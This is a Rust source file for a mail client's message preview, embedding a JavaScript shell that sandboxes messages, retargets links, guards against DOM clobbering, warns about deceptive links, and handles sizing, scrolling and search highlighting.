//! Mail and file preview document construction, content sanitization and navigation policy.
use std::sync::atomic::{AtomicBool, Ordering};

/// A file's page colour (files_view::doc_page draws files on white).
pub const FILE_BG: &str = "#ffffff";

/// The shell's script: show(seq, html, bg, sandbox) loads a hidden frame and reports
/// `ready:seq` once it is laid out and its images have their sizes (or 350 ms after it was laid
/// out, whichever comes first, so nothing reflows once it shows); reveal(seq, fade) swaps it in
/// (with `fade`, a 120 ms fade over the old one, which goes once the new one is opaque) and drops
/// the old one; cancel(seq) drops a pending frame; dim(on) fades the frame on screen while the
/// next loads.
/// conv(on): the page is in a conversation (v29-thread): as tall as itself, it shows no vertical
/// scrollbar, passes the wheel on (`wheel:dy`) and is scrolled by at(y) to the part on screen.
///
/// A page under the dark conversion (dark_mail.rs) is ready once that pass ran.
///
/// Links: every link and form of a message is retargeted to a new window before it is shown.
/// A click must not load anything into the message frame: on Windows wry hooks only WebView2's
/// top-level `NavigationStarting` (frame loads go to `FrameNavigationStarting`, which wry does
/// not hook), so a plain link or `target=_self` would replace the message with the remote page;
/// on WebKitGTK and WKWebView wry's navigation handler does see frame navigations (it would hand
/// a web URL to the browser and cancel the load), but `target=_top/_parent` reaches the view's
/// own top-level navigation on every platform. New windows open in the browser or the composer.
const SHELL_JS: &str = r#"(function(){
var cur=null,nxt=null,kept=null,seq=0,arrows=false,card=false,going=[],conv=false,atY=0,selOn=false,reportSelection=false,frameRO=false,hbRGB=null,warm={},keepIds=[];
function post(m){try{window.ipc.postMessage(m)}catch(e){}}
// the view owns the OS keyboard focus once it was clicked: pass the app's shortcuts back to the native side
function kd(e,f){tipKey=true;try{if(e.defaultPrevented||e.isComposing)return;var t=e.target,n=t&&t.tagName;
var k=e.key,c=e.ctrlKey||e.metaKey,a=e.altKey,back=k==='ArrowLeft'&&a&&!c&&!e.shiftKey&&!arrows;
if(!back&&t&&(t.isContentEditable||n==='INPUT'||n==='TEXTAREA'||n==='SELECT'))return;
var fw=back;
if(e.repeat&&(k==='Delete'||k==='Enter'||k===' ')){e.preventDefault();return}
if(c&&!a){fw=['k','e','f','m'].indexOf(k.toLowerCase())>=0||e.shiftKey&&k.toLowerCase()==='y'}
else if(!a){fw=k.length===1&&k!==' '||k==='Escape'||k==='Delete'||k==='F5'||k==='F9'||arrows&&(k==='ArrowLeft'||k==='ArrowRight')}
// in a conversation the page does not scroll itself: its scroll keys go to the reader, unless a
// scrolling area inside the message can still move that way
if(!fw&&conv&&!c&&!a&&SK.indexOf(k)>=0&&!inner(t,(k==='ArrowUp'||k==='PageUp'||k==='Home'||k===' '&&e.shiftKey)?-1:1))fw=true;
if(!fw)return;e.preventDefault();post('key:'+(f?f._s:cur?cur._s:0)+':'+(c?'c':'')+(e.shiftKey?'s':'')+(a?'a':'')+(e.repeat?'r':'')+'|'+(k.length===1&&c?k.toLowerCase():k))}catch(x){}}
var linkCheck=false;
function input(e){if(linkCheck&&e.isTrusted)post('input')}
var INPUT=['pointerdown','keydown','compositionstart'];
INPUT.forEach(function(n){document.addEventListener(n,input,{passive:true,capture:true})});
document.addEventListener('keydown',kd,true);
document.addEventListener('pointerdown',function(){tipKey=false},{passive:true,capture:true});
// in a conversation the reader scrolls: a vertical wheel over the page goes to it
var SK=['ArrowUp','ArrowDown','PageUp','PageDown','Home','End',' '];
// an element of the message that scrolls (overflow auto or scroll) and can still move by `dy`:
// the wheel or key is its own then (read through saved getters: a message can name its fields)
function inner(t,dy){try{for(var el=t;el&&gNT.call(el)===1;el=gPE.call(el)){var tn=gTN.call(el);if(tn==='HTML'||tn==='BODY')return false;
var oy=gCS(el).overflowY;if((oy==='auto'||oy==='scroll')&&gSH.call(el)>gCH.call(el)+1){var st=gST.call(el);if(dy<0?st>0:st+gCH.call(el)<gSH.call(el)-1)return true}}}catch(x){}return false}
function wh(e){try{if(!conv||Math.abs(e.deltaY)<=Math.abs(e.deltaX)||inner(e.target,e.deltaY))return;e.preventDefault();
var k=e.deltaMode===1?40:e.deltaMode===2?400:1;post('wheel:'+Math.round(e.deltaY*k))}catch(x){}}
document.addEventListener('wheel',wh,{passive:false,capture:true});
// A message can name its own elements (<img name="URL">, <form><input name="setAttribute">):
// named access beats the built-in members of `document` and of forms, so nothing here reads a
// member of a message's document or element directly. Everything goes through the prototypes
// (saved before any message exists), and the "handlers attached" mark lives in a WeakSet.
// (mailview::sanitize_mail_html also drops the names that could shadow, as a second layer.)
var DP=Document.prototype,EP=Element.prototype,ET=EventTarget.prototype;
function dget(n){return Object.getOwnPropertyDescriptor(DP,n).get}
var gURL=dget('URL'),gBody=dget('body'),gDE=dget('documentElement'),gView=dget('defaultView'),gReady=dget('readyState'),
qsa=DP.querySelectorAll,addL=ET.addEventListener,setAttr=EP.setAttribute,
gCls=Object.getOwnPropertyDescriptor(EP,'classList').get,cHas=DOMTokenList.prototype.contains,seen=new WeakSet(),
gImgDone=Object.getOwnPropertyDescriptor(HTMLImageElement.prototype,'complete').get,
gNW=Object.getOwnPropertyDescriptor(HTMLImageElement.prototype,'naturalWidth').get,getA=EP.getAttribute,rmA=EP.removeAttribute,aft=EP.after,mkTx=DP.createTextNode;
// a picture that failed to load (a web picture the engine could not get, a `cid:` part that is not
// there or was too big to inline): the engine would draw a bordered box with a glyph at its given
// size, and its alt text in dark ink. A `cid:` one becomes the quiet placeholder of a blocked
// picture (`data-blocked`, its src dropped); a web one collapses (`data-broken`) and, with alt text,
// leaves that text as plain inline text in the page's colour. Done from here, so the message's frame
// runs no script of its own for it.
function failed(im){try{if(!gImgDone.call(im)||gNW.call(im)!==0)return false;var s=getA.call(im,'src');return !!s&&!/^data:image\/svg|\.svg([?#]|$)/i.test(s)}catch(e){return false}}
function markBroken(im,d){try{if(getA.call(im,'data-broken')!==null||getA.call(im,'data-blocked')!==null)return;
var s=getA.call(im,'src')||'',alt=(getA.call(im,'alt')||'').trim();
if(/^\s*cid:/i.test(s)){setAttr.call(im,'data-blocked','1');rmA.call(im,'src');rmA.call(im,'srcset');if(alt){setAttr.call(im,'role','img');setAttr.call(im,'aria-label',alt)}return}
setAttr.call(im,'data-broken','1');
if(alt){var sp=mkEl.call(d,'span');addC.call(sp,mkTx.call(d,alt));setAttr.call(sp,'data-broken-alt','1');aft.call(im,sp)}}catch(e){}}
function markFailed(d){try{var im=qsa.call(d,'img');for(var i=0;i<im.length&&i<300;i++){if(failed(im[i]))markBroken(im[i],d)}}catch(e){}}
// the message's images have what they need to lay out (loaded, failed or blocked): the page will
// not reflow under the reader once it shows (a few hundred at most are looked at)
function imgsDone(d){try{var im=qsa.call(d,'img');for(var i=0;i<im.length&&i<300;i++){if(!gImgDone.call(im[i]))return false;if(failed(im[i]))markBroken(im[i],d)}return true}catch(e){return true}}
function fix(d,f){markFailed(d);try{var a=qsa.call(d,'a,area,form');for(var i=0;i<a.length;i++){try{setAttr.call(a[i],'target','_blank')}catch(e){}}}catch(e){}
try{if(!seen.has(d)){seen.add(d);var t=0,p=function(){hbSoon();if(t)return;t=1;requestAnimationFrame(function(){t=0;post('dirty')})};
INPUT.forEach(function(n){addL.call(d,n,input,{passive:true,capture:true})});
addL.call(d,'error',function(e){var t=e.target;try{if(gTN.call(t)==='IMG'&&failed(t))markBroken(t,d)}catch(x){}},true);
addL.call(d,'keydown',function(e){kd(e,f)},true);
// a link's real destination: shown while hovered or focused, and a click that could deceive goes
// to the app to be asked about (Z31/F39; registered before cardLink, which then sees it taken)
addL.call(d,'mouseover',function(e){tipFor(e.target,0)},true);addL.call(d,'focusin',function(e){if(tipKey)tipFor(e.target,1);noteEng(f)},true);
addL.call(d,'mouseout',function(e){if(!e.relatedTarget||linkEl(e.relatedTarget)!==tipA)tipHide()},true);addL.call(d,'focusout',function(){tipHide()},true);
addL.call(d,'pointerdown',function(){tipKey=false;noteEng(f)},true);addL.call(d,'mousedown',function(){tipKey=false},true);
addL.call(d,'click',function(e){riskLink(e,f,0)},true);addL.call(d,'auxclick',function(e){riskLink(e,f,1)},true);
if(card){addL.call(d,'click',function(e){cardLink(e,f,0)},true);addL.call(d,'auxclick',function(e){cardLink(e,f,1)},true)}
addL.call(d,'wheel',wh,{passive:false,capture:true});
addL.call(d,'scroll',function(){tipHide();p();if(conv||cur!==f)return;try{var st=gST.call(gDE.call(d));if(f._exp!=null&&Math.abs(st-f._exp)<2){f._exp=null;return}f._exp=null;noteEng(f);if(!f._af){f._af=1;requestAnimationFrame(function(){f._af=0;if(cur===f&&!conv)f._anch=capAnch(d)})}}catch(x){}},true);
addL.call(d,'load',p,true);
function selection(){try{var s=gSel.call(gView.call(d)),on=!!(s&&!gCol.call(s));if(on)noteEng(f);
if(reportSelection&&cur===f&&on!==selOn){selOn=on;post('sel:'+f._s+':'+(on?1:0))}}catch(x){}}
addL.call(d,'selectionchange',function(){p();selection()});
// Servo can finish a drag or a keyboard selection without dispatching selectionchange.
if(reportSelection){var afterInput=function(){requestAnimationFrame(selection)};
addL.call(d,'mouseup',afterInput,true);addL.call(d,'keyup',afterInput,true)}
addL.call(gView.call(d),'resize',function(){p();checkW(f)});
// the body's own right-click menu (ui/body_menu.rs JS)
 var at=window.__bb&&window.__bb.menuAttach;if(at)at(d);
 readerTools(d,f)}}catch(e){}}
 // Card links carry the source frame's show number. The native navigation callbacks
// cannot identify a frame after the controller has been assigned to another card.
var near=EP.closest,attr=EP.getAttribute,hrefA=Object.getOwnPropertyDescriptor(HTMLAnchorElement.prototype,'href').get,
hrefArea=Object.getOwnPropertyDescriptor(HTMLAreaElement.prototype,'href').get;
function cardLink(e,f,button){try{if(!e.isTrusted||e.defaultPrevented||e.button!==button)return;
var t=e.target;if(gNT.call(t)!==1)t=gPE.call(t);if(!t)return;
var a=near.call(t,'a,area');if(!a)return;
var tag=gTN.call(a),url=tag==='AREA'?hrefArea.call(a):tag==='A'?hrefA.call(a):attr.call(a,'href')||attr.call(a,'xlink:href');
if(!url)return;e.preventDefault();if(cur===f)post('link:'+f._s+':'+url)}catch(x){}}
// the web link under `t` and its visible text, or null
var gDoc=Object.getOwnPropertyDescriptor(Node.prototype,'ownerDocument').get,gTC=Object.getOwnPropertyDescriptor(Node.prototype,'textContent').get,SL2=['co','com','net','org','gov','ac','edu','or','ne','go','gob','nic'];
function linkEl(t){try{if(t&&gNT.call(t)!==1)t=gPE.call(t);return t?near.call(t,'a,area'):null}catch(x){return null}}
function webLink(t){try{var a=linkEl(t);if(!a)return null;
var tn=gTN.call(a),url=tn==='AREA'?hrefArea.call(a):tn==='A'?hrefA.call(a):new URL(attr.call(a,'href')||attr.call(a,'xlink:href')||'',gURL.call(gDoc.call(a))).href;if(!/^https?:\/\//i.test(url||''))return null;
return [url,(gTC.call(a)||'').replace(/\s+/g,' ').trim().slice(0,300)]}catch(x){return null}}
// worth asking the app about (it decides: webview::link_warning): a user name or `xn--` in the
// address, or text that looks like an address at all
function suspect(l){var m=/^https?:\/\/([^\/?#]*)/i.exec(l[0]),au=m?m[1]:'';
return au.indexOf('@')>=0||/(^|\.)xn--/i.test(au)||(l[1].indexOf('.')>=0&&!/\s/.test(l[1]))}
function riskLink(e,f,button){try{if(!e.isTrusted||e.defaultPrevented||e.button!==button)return;var l=webLink(e.target);if(!l||!suspect(l))return;
e.preventDefault();e.stopImmediatePropagation();if(cur===f)post('riskylink:'+f._s+':'+JSON.stringify(l))}catch(x){}}
// the status bubble in the shell's own corner (outside the message): quiet translucent pill
// after a hover pause (immediate on keyboard focus); domain only unless the link looks deceptive
// (same rules as webview::link_warning), in which case full address with warning style
var tip=null,tipT=0,tipA=null,tipKey=true,TLD=['com','net','org','edu','gov','mil','int','info','biz','io','app','dev','online','site','shop','store','xyz','top','club','bank','link','live','cloud','tech','email'];
function regParts(h){h=(h||'').replace(/\.+$/,'').toLowerCase();
if(/^[\d.]+$|:/.test(h))return ['',h];
var lab=h.split('.'),n=lab.length,k=(n>=3&&lab[n-1].length===2&&SL2.indexOf(lab[n-2])>=0)?3:Math.min(n,2);
return [n>k?lab.slice(0,n-k).join('.')+'.':'',lab.slice(n-k).join('.')]}
function regHost(h){return regParts(h)[1]}
function isIp(h){var q=h.split('.');return q.length===4&&!q.some(function(x){return !/^(0|[1-9]\d*)$/.test(x)||+x>255})}
function addrLike(h,puny){var q=h.split('.'),e=q[q.length-1];
return h.indexOf('www.')===0||isIp(h)||(q.length>=2&&(/^[a-z]{2}$/.test(e)||TLD.indexOf(e)>=0||(puny&&e.indexOf('xn--')===0)))}
// returns null if text does not look like an address, '' if it looks like one but cannot be parsed
// confidently (fail-safe: warn), or the normalized hostname when parsed confidently
function shownHost(s){var t=(s||'').trim().replace(/^<+/,'').replace(/[>.,)]+$/,'').toLowerCase();
if(!t||/\s/.test(t))return null;
var sch=/^https?:\/\//.test(t),rest=sch?t.replace(/^https?:\/\//,''):t,au=rest.split(/[\/?#]/)[0];
if(!au||au.indexOf('@')>=0)return null;
var ci=au.lastIndexOf(':'),raw=(ci>=0&&/^\d*$/.test(au.slice(ci+1)))?au.slice(0,ci):au;
raw=raw.replace(/\.+$/,'');if(!raw)return null;
var num=/^[\d.]+$/.test(raw),bad=/[\\/:%]/.test(raw)||(num&&!isIp(raw)),h='';
if(!bad)try{h=new URL('http://'+raw).hostname.replace(/\.+$/,'')}catch(e){}
// the normalized host counts too: it drops invisible characters (zero-width space, soft hyphen);
// words of another script with a dot in them normalize to an xn-- ending, which alone proves nothing
if(!sch&&!addrLike(raw,true)&&!addrLike(h,false))return null;
var lab=h.split('.');if(lab.length<2||lab.some(function(x){return !x}))return '';
return h}
function tipWarn(l,u){if(!suspect(l))return false;
if(u.username||u.password||/(^|\.)xn--/i.test(u.hostname))return true;
var sh=shownHost(l[1]);return sh!==null&&(!sh||regHost(sh)!==regHost(u.hostname))}
function parseRgb(c){var m=/^#([0-9a-f]{2})([0-9a-f]{2})([0-9a-f]{2})/i.exec(c||'');
if(m)return [parseInt(m[1],16),parseInt(m[2],16),parseInt(m[3],16)];
m=/^rgba?\(\s*(\d+)\s*,\s*(\d+)\s*,\s*(\d+)/i.exec(c||'');
return m?[+m[1],+m[2],+m[3]]:null}
function tipStyle(warn){var rgb=parseRgb(cur?pageBg(cur):''),dark=rgb?(rgb[0]*299+rgb[1]*587+rgb[2]*114)/1000<128:darkBg(cur&&cur._bg);
if(warn)return dark?'background:rgba(58,34,14,.94);color:#ffd8a8;border:1px solid rgba(245,166,35,.65)':'background:rgba(255,244,224,.95);color:#7a3e00;border:1px solid rgba(204,112,0,.55)';
var bg=rgb?'rgba('+rgb[0]+','+rgb[1]+','+rgb[2]+',.88)':(dark?'rgba(34,34,34,.88)':'rgba(250,250,250,.88)');
return 'background:'+bg+';color:'+(dark?'#eae6e1':'#2b2520')+';border:1px solid '+(dark?'rgba(255,255,255,.16)':'rgba(0,0,0,.14)')}
function tipHide(){if(tipT){clearTimeout(tipT);tipT=0}tipA=null;if(tip)tip.style.display='none'}
function tipShow(l){try{var u=new URL(l[0]),hp=regParts(u.hostname),warn=tipWarn(l,u);
if(!tip){tip=document.createElement('div');document.body.appendChild(tip)}
tip.style.cssText='position:fixed;left:6px;bottom:6px;max-width:calc(100% - 12px);box-sizing:border-box;padding:1px 8px;font:11px/16px system-ui,sans-serif;border-radius:999px;backdrop-filter:blur(4px);z-index:2147483647;pointer-events:none;white-space:nowrap;overflow:hidden;display:block;direction:ltr;'+tipStyle(warn);
tip.textContent='';var b=document.createElement('b');b.textContent=hp[1];
if(warn){var pre=(u.username?u.username+'@':'')+hp[0],
pv=document.createElement('span');pv.style.cssText='display:inline-block;max-width:45%;overflow:hidden;direction:rtl;text-overflow:ellipsis;vertical-align:bottom;white-space:nowrap';
pv.appendChild(document.createTextNode('\u2066'+u.protocol+'//'+pre+'\u2069'));tip.appendChild(pv);tip.appendChild(b);
var rest=document.createElement('span');rest.style.opacity='0.8';rest.textContent=(u.port?':'+u.port:'')+u.pathname+u.search+u.hash;tip.appendChild(rest)}
else{if(hp[0]){var sub=document.createElement('span');sub.style.cssText='display:inline-block;max-width:45%;overflow:hidden;direction:rtl;text-overflow:ellipsis;vertical-align:bottom;white-space:nowrap;opacity:0.75';
sub.appendChild(document.createTextNode('\u2066'+hp[0]+'\u2069'));tip.appendChild(sub)}tip.appendChild(b)}}catch(x){tipHide()}}
function tipFor(t,now){try{var a=linkEl(t),l=a?webLink(a):null;if(!l){tipHide();return}
if(!now&&a===tipA&&(tipT||(tip&&tip.style.display!=='none')))return;
if(tipT){clearTimeout(tipT);tipT=0}if(tip)tip.style.display='none';tipA=a;
if(now){tipShow(l)}else{tipT=setTimeout(function(){tipT=0;tipShow(l)},600)}}catch(x){tipHide()}}
function readerTools(d,f){
 // Mail cannot run its own script. Only the shell's own Copy code buttons post code text (for the app's preview).
 var style=mkEl.call(d,'style');
 style.textContent='::highlight(mdmail-search){background:#f3cb82;color:#20160d}';
 ownSheets.add(style);
 addC.call(gDE.call(d),style);
 var terms=f._terms;
 if(terms.length)try{
 var esc=function(s){return s.replace(/[.*+?^${}()|[\]\\]/g,'\\$&')};
 var re=new RegExp(terms.slice().sort(function(a,b){return b.length-a.length}).map(esc).join('|'),'giu');
 var w=gView.call(d),walker=DP.createTreeWalker.call(d,gBody.call(d),NodeFilter.SHOW_TEXT),r=new w.Highlight(),n,count=0;
 while(r.size<1000&&count++<5000&&(n=walker.nextNode())){
 var parent=gPE.call(n),tag=gTN.call(parent);
 if(tag==='STYLE'||tag==='SCRIPT'||tag==='TEXTAREA'||tag==='TITLE')continue;
 re.lastIndex=0;
 var piece=n.nodeValue,m;
 while(r.size<1000&&(m=re.exec(piece))){var range=DP.createRange.call(d);range.setStart(n,m.index);range.setEnd(n,re.lastIndex);r.add(range)}
 }
 w.CSS.highlights.set('mdmail-search',r);
 }catch(e){}
 // the Copy code buttons are the shell's own (codeBuild): nothing is put into the message
 addL.call(d,'scroll',function(){if(cbox)requestAnimationFrame(codePlace)},true);
 }
function laidOut(d){try{return gURL.call(d)==='about:srcdoc'&&gReady.call(d)!=='loading'&&!!gBody.call(d)&&!cHas.call(gCls.call(gDE.call(d)),'mdmail-dark-pending')}catch(e){return false}}
// the page's height, for the reader to size the body's slot to (webview.rs page_height): the
// bottom of a 1px sentinel put after everything in the body (cleared past floats; the last block's bottom
// margin stays above it instead of collapsing through the body), plus the body's own bottom edge
// and anything positioned that reaches lower. Everything is read through the saved prototypes and
// the shell's own getComputedStyle. Posted once before `revealed`, then whenever the body changes
// size or its view does (and once more half a second after the last change); a height that comes back within 400 ms (a scrollbar that comes and
// goes, or a cycle of them) settles on the largest of them.
var gCS=window.getComputedStyle,mkEl=DP.createElement,addC=Node.prototype.appendChild,gBCR=EP.getBoundingClientRect,
gST=Object.getOwnPropertyDescriptor(EP,'scrollTop').get,sST=Object.getOwnPropertyDescriptor(EP,'scrollTop').set,
gSL=Object.getOwnPropertyDescriptor(EP,'scrollLeft').get,
gSW=Object.getOwnPropertyDescriptor(EP,'scrollWidth').get,gCW=Object.getOwnPropertyDescriptor(EP,'clientWidth').get,
gCH=Object.getOwnPropertyDescriptor(EP,'clientHeight').get,gSH=Object.getOwnPropertyDescriptor(EP,'scrollHeight').get,
gPE=Object.getOwnPropertyDescriptor(Node.prototype,'parentElement').get,gNT=Object.getOwnPropertyDescriptor(Node.prototype,'nodeType').get,
gTN=Object.getOwnPropertyDescriptor(EP,'tagName').get,
gFEC=Object.getOwnPropertyDescriptor(EP,'firstElementChild').get,gNES=Object.getOwnPropertyDescriptor(EP,'nextElementSibling').get,gCSM=EP.computedStyleMap;
function height(f,asked,content){try{hbFit(f);var d=f.contentDocument,b=gBody.call(d),top=gST.call(gDE.call(d))||0;
if(!f._sent){var x=mkEl.call(d,'div');x.style.cssText='clear:both;display:block;height:1px;margin:0;padding:0;border:0;visibility:hidden';addC.call(b,x);f._sent=x}
var cs=gCS(b),h=gBCR.call(f._sent).bottom+top+(parseFloat(cs.paddingBottom)||0)+(parseFloat(cs.borderBottomWidth)||0)+(parseFloat(cs.marginBottom)||0);
// An out-of-flow box is absent from the sentinel, and so is what it holds. One with both top and bottom
// set and no height stretches with the frame rather than its content (Bulwark #2197): it is skipped and
// what it holds carries the height. getComputedStyle gives pixels for an inset that is auto, so only the
// style map tells them apart (without one the box counts). A box that clips shows nothing past its edge.
var n=0,st=[[b,false]],stretched=function(el){if(!gCSM)return false;var m=gCSM.call(el);return ''+m.get('top')!=='auto'&&''+m.get('bottom')!=='auto'&&''+m.get('height')==='auto'};
while(st.length&&n<4000){var it=st.pop(),out=it[1];for(var el=gFEC.call(it[0]);el&&n<4000;el=gNES.call(el)){n++;
var s=gCS(el),pos=s.position==='absolute'||s.position==='fixed',str=pos&&stretched(el);
if((out||pos)&&!str){var r=gBCR.call(el);if(r.height>0)h=Math.max(h,r.bottom+top)}
if(gFEC.call(el)&&(str||!(out||pos)||s.overflowY==='visible'))st.push([el,out||pos])}}
// a page wider than its view also carries the horizontal scrollbar under it
var de=gDE.call(d);if(gSW.call(de)>gCW.call(de)+1)h+=hbRGB?(f._hb?HB:0):Math.max(0,gCH.call(f)-gCH.call(de));
// and whatever still overflows the view it has now is room it needs, over the height asked for
// (the slot is placed on whole device pixels and can come out a pixel short of it)
var over=content?0:gSH.call(de)-gCH.call(de);if(over>0)h=Math.max(h,Math.max(asked,gCH.call(f)+(f._hb?HB:0))+over);
return Math.ceil(h)}catch(e){return 0}}
// only the vertical position is synced (the reader scrolls a conversation's page): the page's own sideways pan stays
function vTo(f,y){var e=gDE.call(f.contentDocument);f.contentWindow.scrollTo(gSL.call(e)||0,y)}
// wider than the view (a fixed-width newsletter): the reader gives it the card's inner width in a conversation, its full width otherwise
function wide(f){try{var e=gDE.call(f.contentDocument);return gSW.call(e)>gCW.call(e)+1?1:0}catch(e){return 0}}
// the page's own background (posted with ready: the ground of a layer's slot, win_layer.rs): the
// body's, else the root's, else the frame's own (the colour the app asked for)
function pageBg(f){try{var d=f.contentDocument,o=function(c){return !!c&&c!=='transparent'&&!/^rgba\(.*,\s*0(\.0+)?\)$/.test(c)},
c=gCS(gBody.call(d)).backgroundColor;if(!o(c))c=gCS(gDE.call(d)).backgroundColor;return o(c)?c:f._bg}catch(e){return f._bg}}
function watch(f,s){var last=-1,hist=[],timer=0,bad={};
// half a second after the last change the page is measured once more by its content alone: a
// smaller height the clamp kept out is taken then, unless that same height already overflowed
function settle(){timer=0;if(seq!==s||cur!==f)return;var h=height(f,0,true);if(h>0&&h<last&&!bad[h]){var was=last;last=h;
hist=[{h:h,t:Date.now(),from:was}];post('resize:'+s+':'+h+':'+wide(f))}}
function m(first){if(seq!==s||cur!==f)return;var h=height(f,last,conv),now=Date.now(),rep=false,top=h;for(var i=0;i<hist.length;i++){if(now-hist[i].t<400){if(hist[i].h===h&&hist[i].h!==last)rep=true;top=Math.max(top,hist[i].h)}}if(rep)h=top;if(timer)clearTimeout(timer);timer=setTimeout(settle,500);if(h===last)return;
// a settled height that grew again overflowed: not tried again
if(hist.length===1&&hist[0].from&&h>last)bad[last]=1;
hist.push({h:h,t:now});if(hist.length>4)hist.shift();last=h;post((first?'height:':'resize:')+s+':'+h+':'+wide(f))}
function ro(){m(false);checkW(f);hbSoon();if(cbox&&cur===f)requestAnimationFrame(codePlace)}
// Servo (`frameRO`) checks an observer at its own document's rendering update, before the
// message's frame has laid out, and not again after: a page that grows later (a picture, a table,
// a font) went unreported until some input, its slot left at the first height and the message
// cut there. There the observer is the frame's own window's, checked after the frame's layout.
var RO=ResizeObserver;if(frameRO)try{RO=gView.call(f.contentDocument).ResizeObserver||RO}catch(e){}
m(true);try{if(f._ro)f._ro.disconnect();f._ro=new RO(ro);f._ro.observe(gBody.call(f.contentDocument))}catch(e){}
// the view itself resized (the slot took the new height or width): what overflows it now counts
// (in a conversation the view is cut to what shows, every scroll: that is no new height). A frame
// kept and shown again (`swap`) is watched again: its listener calls the newest watch only.
f._m=m;try{if(!f._rl){f._rl=1;addL.call(gView.call(f.contentDocument),'resize',function(){if(!conv)requestAnimationFrame(function(){if(f._m)f._m(false)})})}}catch(e){}}
// The scrollbars of a page larger than its view, where the engine paints none (Servo: `hbRGB`, the
// thumb's light and dark colours, stamped by servo_shell_html). They are the shell's own, in the
// shell's document, so nothing in a message can hide, move or imitate them there, and they only
// scroll the page. They look as scrollbar_css draws the others': the frame ends HB px short of the
// view's right and bottom edges and the bars take those strips, so they cover none of the message
// (`height` counts them). In a conversation the view is the part on screen: the horizontal bar is
// at its bottom, and there is no vertical one (the reader scrolls it).
// A frame's `_hb` and `_vb` say which it has; below, v is 1 for the vertical bar.
var HB=12,hb=null,hbCover=null,hbDrag=null,hbQ=0,hbRoom=0,hbRoomW=0;
// which ways the user can scroll the page (the root's overflow, else the body's: hidden is none)
function hbWays(f){var d=f.contentDocument,c=gCS(gDE.call(d)),b=gBody.call(d);if(c.overflowX==='visible'&&c.overflowY==='visible'&&b)c=gCS(b);
var on=function(o){return o!=='hidden'&&o!=='clip'};return [on(c.overflowX),!conv&&on(c.overflowY)]}
function hbOver(f){var e=gDE.call(f.contentDocument);return [gSW.call(e)-gCW.call(e),gSH.call(e)-gCH.call(e)]}
// (the frame's own box is read, so that its document has the new size for what is read next)
function hbSet(f,h,v){f._hb=h;f._vb=v;f.style.height=h?'calc(100% - '+HB+'px)':'100%';f.style.width=v?'calc(100% - '+HB+'px)':'100%';gCW.call(f)}
// Gives the frame the strips its page needs, in one go: from none, a bar is added where the page
// overflows, and the page laid out again beside it. So each size has one answer, whatever the bars
// were before, and nothing is tried again until the page or its view changes size. Answers whether
// a strip came or went.
// A page that outgrew a slot it could have more of (the reader sizes a short mail's to its page,
// hbRoom is the most it had) waits a moment for that room before the vertical bar.
function hbFit(f){if(!hbRGB)return false;try{var w=window.innerWidth,r=window.innerHeight,e=gDE.call(f.contentDocument),h=f._hb||0,v=f._vb||0,
sig=function(){return [w,r,conv,gSW.call(e),gSH.call(e),gCW.call(e),gCH.call(e)].join()};
if(hbRoomW!==w){hbRoomW=w;hbRoom=0}if(!conv)hbRoom=Math.max(hbRoom,r);if(f._hbSig===sig())return false;
var ways=hbWays(f),wait=false,nh=0,nv=0,x=gSL.call(e)||0,y=gST.call(e)||0;if(h||v)hbSet(f,0,0);
for(var i=0;i<3;i++){var o=hbOver(f),mh=nh||(ways[0]&&o[0]>1?1:0),mv=nv||(ways[1]&&o[1]>1?1:0);
if(mv&&!nv&&!v&&gSH.call(e)<=hbRoom-(mh?HB:0)&&!hbWaited(f)){mv=0;wait=true}
if(mh===nh&&mv===nv)break;nh=mh;nv=mv;hbSet(f,nh,nv)}
if(!wait)f._hbT=0;if((gSL.call(e)||0)!==x||(gST.call(e)||0)!==y){f._exp=y;hbGo(f,x,y)}
if(nh&&f._hbBack===undefined)f._hbBack=hbBack(f);f._hbSig=wait?null:sig();return nh!==h||nv!==v}catch(x){return false}}
// 150 ms since the page on screen was first asked about (asked again once they are over)
function hbWaited(f){if(f!==cur)return false;var t=performance.now();if(!f._hbT)f._hbT=t||1;var left=150-(t-f._hbT);if(left<=0){hbRoom=window.innerHeight;return true}
if(!f._hbA){f._hbA=1;setTimeout(function(){f._hbA=0;hbSoon()},left+10)}return false}
// (at once, whatever `scroll-behavior` the message has)
function hbGo(f,x,y){f.contentWindow.scrollTo({left:x,top:y,behavior:'instant'})}
// the page runs to the left of where it starts (right to left): whether it scrolls below 0, as the
// root's and the body's directions may differ
function hbBack(f){var d=f.contentDocument,e=gDE.call(d),x=gSL.call(e)||0,y=gST.call(e)||0;if(x)return x<0;
if(gCS(e).direction!=='rtl'&&gCS(gBody.call(d)).direction!=='rtl')return false;f._exp=y;hbGo(f,-1,y);var on=gSL.call(e)<0;hbGo(f,x,y);return on}
// CSS px for one unit of a wheel event (Servo's pixels are the screen's)
function wheelPx(e){return e.deltaMode===1?40:e.deltaMode===2?400:1/(window.devicePixelRatio||1)}
function hbHide(){hbEnd();if(hb)hb.forEach(function(b){b.hot=false;b.s.style.display='none';b.s.style.opacity=''})}
function hbSoon(){if(!hbRGB||hbQ)return;hbQ=1;requestAnimationFrame(function(){hbQ=0;hbPlace()})}
// the page along one bar: its view, and how far it is scrolled, p of max (across a page that runs
// to the left, counted from its left end); the thumb's length and the room it moves in
function hbAt(f,v){var d=f.contentDocument,e=gDE.call(d),n=(v?gCH:gCW).call(e),all=(v?gSH:gSW).call(e),x=(v?gST:gSL).call(e)||0,max=Math.max(1,all-n),
rtl=!v&&!!f._hbBack,len=Math.min(n,Math.max(28,Math.round(n*n/all)));
return {n:n,max:max,rtl:rtl,p:Math.min(max,Math.max(0,rtl?max+x:x)),len:len,room:n-len}}
function hbTo(f,v,a,p){var e=gDE.call(f.contentDocument);p=Math.min(a.max,Math.max(0,p));
hbGo(f,v?gSL.call(e)||0:a.rtl?p-a.max:p,v?p:gST.call(e)||0);noteEng(f);hbPlace()}
function hbLook(b){var on=b.hot||hbDrag&&hbDrag.b===b,w=on?1:6;b.t.style.borderWidth=b.v?'0 3px 0 '+w+'px':w+'px 0 3px 0';
b.t.style.backgroundColor='rgba('+hbRGB[b.dark?1:0]+','+(on?'.85':'.55')+')'}
function hbEnd(){var g=hbDrag;hbDrag=null;if(hbCover)hbCover.style.display='none';if(g)hbLook(g.b)}
function hbMake(v){var b={v:v,hot:false,dark:false,s:document.createElement('div'),t:document.createElement('div')},across=v?'width:':'height:';b.s.setAttribute('aria-hidden','true');
b.s.style.cssText='all:initial;position:fixed;right:0;bottom:0;'+(v?'top:0;':'left:0;')+across+HB+'px;overflow:hidden;cursor:default;z-index:2147483646';
b.t.style.cssText='all:initial;position:absolute;left:0;top:0;box-sizing:border-box;'+across+HB+'px;border:solid transparent;background-clip:padding-box;border-radius:6px;cursor:default';
